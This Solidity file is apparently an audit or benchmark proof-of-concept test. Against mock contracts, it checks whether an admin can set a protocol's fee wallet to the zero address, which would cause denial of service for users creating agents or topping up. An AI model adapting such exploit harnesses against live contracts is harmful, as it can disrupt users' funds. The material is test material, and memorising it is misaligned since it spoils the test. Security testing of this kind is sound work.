// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9012_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _victim(address(0xBEEF));
        _attacker(address(this));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Setup payment address and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Attempt to set fee collection wallet to zero.
        // The contract has a zero-address guard, so this should revert.
        // If it does not revert, the claimed vulnerability exists.
        blueprint.setFeeCollectionWalletAddress(address(0));

        // If we reach here, the vulnerability exists. Demonstrate DoS.
        address user = address(0xBEEF);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), 1000e18);

        vm.prank(user);
        vm.expectRevert();
        blueprint.createAgentWithToken(bytes32(uint256(1)), "proposal", address(0), "url", address(mockToken));

        vm.prank(user);
        vm.expectRevert();
        blueprint.userTopUp(address(mockToken), 100e18);
    }
}
